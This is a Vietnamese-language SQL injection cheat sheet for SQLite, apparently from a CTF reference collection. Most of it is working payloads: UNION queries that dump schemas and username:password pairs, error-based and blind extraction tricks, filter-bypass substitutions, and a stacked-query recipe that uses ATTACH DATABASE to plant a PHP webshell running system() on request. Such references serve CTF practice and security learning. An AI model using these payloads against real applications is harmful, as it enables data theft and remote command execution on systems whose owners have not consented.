# SQLite

SQLite là một tệp cơ sở dữ liệu nằm ngay cạnh ứng dụng, không cần máy chủ riêng. Vì gọn nhẹ nên bài CTF cực kỳ hay dùng, nhất là bài Python và Node.js. SQLite có ít tính năng hơn MySQL hay PostgreSQL: không có hàm chờ, không có cách đọc tệp có sẵn. Bù lại nó dễ đoán và bảng hệ thống `sqlite_master` chứa luôn cả câu lệnh tạo bảng.

> **Đã chạy thử** trên SQLite 3.46 (thư viện `sqlite3` của Python) cho mọi payload trong trang.

## Mục lục

- [Thông tin chung](#thông-tin-chung)
- [Liệt kê bảng và cột](#liệt-kê-bảng-và-cột)
- [UNION mẫu](#union-mẫu)
- [Lấy dữ liệu qua thông báo lỗi](#lấy-dữ-liệu-qua-thông-báo-lỗi)
- [Blind](#blind)
- [Stacked queries và ghi webshell](#stacked-queries-và-ghi-webshell)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Bẫy hay gặp](#bẫy-hay-gặp)

## Thông tin chung

| Mục đích | Cú pháp |
|---|---|
| Comment | `--` (không cần dấu cách), `/* ... */` |
| Phiên bản | `sqlite_version()` |
| Nối chuỗi | `'a'\|\|'b'` |
| Cắt chuỗi, mã ký tự | `substr(s,2,1)`, `unicode('a')`, `char(97,100)` |
| Chuỗi không cần nháy | `char(97,100,109,105,110)`, `CAST(X'61646d696e' AS TEXT)` (đều là `admin`) |
| Kiểu của giá trị | `typeof(x)` |
| Gộp nhiều dòng | `group_concat(cot)`, `group_concat(cot, ',')` |

## Liệt kê bảng và cột

```sql
SELECT group_concat(name) FROM sqlite_master WHERE type='table'
SELECT group_concat(sql) FROM sqlite_master
SELECT group_concat(name) FROM pragma_table_info('users')
```

Câu thứ hai là "đặc sản" của SQLite: cột `sql` lưu nguyên văn câu `CREATE TABLE`, nên bạn có luôn tên bảng, tên cột và kiểu dữ liệu chỉ trong một truy vấn. Từ bản 3.33, `sqlite_schema` là tên khác của `sqlite_master`.

## UNION mẫu

SQLite khá dễ dãi về kiểu dữ liệu, nhưng số cột vẫn phải khớp:

```text
x' UNION SELECT sqlite_version(),NULL-- -
x' UNION SELECT group_concat(name),NULL FROM sqlite_master WHERE type='table'-- -
x' UNION SELECT group_concat(sql),NULL FROM sqlite_master-- -
x' UNION SELECT group_concat(username||':'||password),NULL FROM users-- -
```

## Lấy dữ liệu qua thông báo lỗi

SQLite không có `extractvalue` hay phép ép kiểu báo lỗi như MySQL, PostgreSQL. Nhưng các hàm JSON (có sẵn từ bản 3.38) in nguyên đường dẫn JSON sai vào thông báo lỗi. Biến flag thành "đường dẫn JSON" là nó hiện ra:

```text
Ao thun' AND json_extract('{}',(SELECT flag FROM flags))-- -
x' UNION SELECT json_extract('{}',(SELECT group_concat(flag) FROM flags)),NULL-- -
```

Kết quả thử: `bad JSON path: 'FLAG{...}'`. Dòng đầu phải dùng một giá trị có thật (`Ao thun`). Với `x'`, không dòng nào khớp nên SQLite khỏi tính vế `AND`, lỗi không xảy ra và bạn tưởng payload hỏng.

## Blind

**Kiểu đúng/sai:**

```text
Ao thun' AND unicode(substr((SELECT flag FROM flags),1,1))>69-- -
Ao thun' AND (SELECT flag FROM flags) GLOB 'FLAG{*'-- -
```

SQLite không có hàm `ASCII()`, hãy dùng `unicode()`. `LIKE` không phân biệt hoa thường, còn `GLOB` thì có (và dùng `*`, `?` làm ký tự đại diện).

**Lỗi có điều kiện:** SQLite trả về `NULL` khi chia cho 0 chứ không báo lỗi. Thay vào đó, dùng phép tràn số:

```text
Ao thun' AND 1=(CASE WHEN (1=1) THEN abs(-9223372036854775808) ELSE 1 END)-- -
```

Điều kiện đúng thì lỗi `integer overflow`, sai thì trang bình thường.

**Thời gian:** SQLite không có hàm chờ. Những cách làm chậm còn lại đều dựa vào tính toán nặng (sinh hàng trăm MB dữ liệu ngẫu nhiên), làm chậm cả server của mọi người, nên repo không đưa vào. Hầu như lúc nào bạn cũng dùng được lỗi có điều kiện ở trên thay thế.

## Stacked queries và ghi webshell

Có stacked queries hay không phụ thuộc vào cách ứng dụng gọi SQLite:

| Cách gọi | Nhiều câu lệnh |
|---|---|
| Python `cursor.execute()` | Không: lỗi `You can only execute one statement at a time` |
| Python `executescript()` | Được |
| PHP `SQLite3::exec()` | Được |

Có stacked queries và biết thư mục web (thường là bài PHP), bạn tạo được một tệp `.php` chứa mã:

```sql
ATTACH DATABASE '/var/www/html/s.php' AS x;
CREATE TABLE x.t(c text);
INSERT INTO x.t VALUES('<?php system($_GET[0]); ?>');
```

`ATTACH` tạo một tệp cơ sở dữ liệu mới ở đường dẫn bạn chọn. Tệp này chủ yếu là dữ liệu nhị phân của SQLite, nhưng chuỗi PHP nằm nguyên văn bên trong. PHP bỏ qua phần nhị phân và chạy đoạn `<?php ... ?>`.

## Vượt bộ lọc

| Bị chặn | Thay bằng |
|---|---|
| Dấu cách | `/**/`, `%09`, `%0a`, `%0c`, `%0d` (không dùng được `%0b`) |
| Dấu nháy | `char(97,100,109,105,110)`, `CAST(X'61646d696e' AS TEXT)` |
| `=` | `LIKE`, `GLOB`, `IN`, `BETWEEN` |
| `sqlite_master` | `sqlite_schema`, `sqlite_temp_master` |

## Bẫy hay gặp

- `1/0` trả về `NULL`, không báo lỗi.
- `||` là nối chuỗi, không phải OR.
- `LIKE` không phân biệt hoa thường, `GLOB` thì có.
- `LIMIT` nhận được truy vấn con: `LIMIT (SELECT CASE WHEN điều_kiện THEN 2 ELSE 1 END)`.
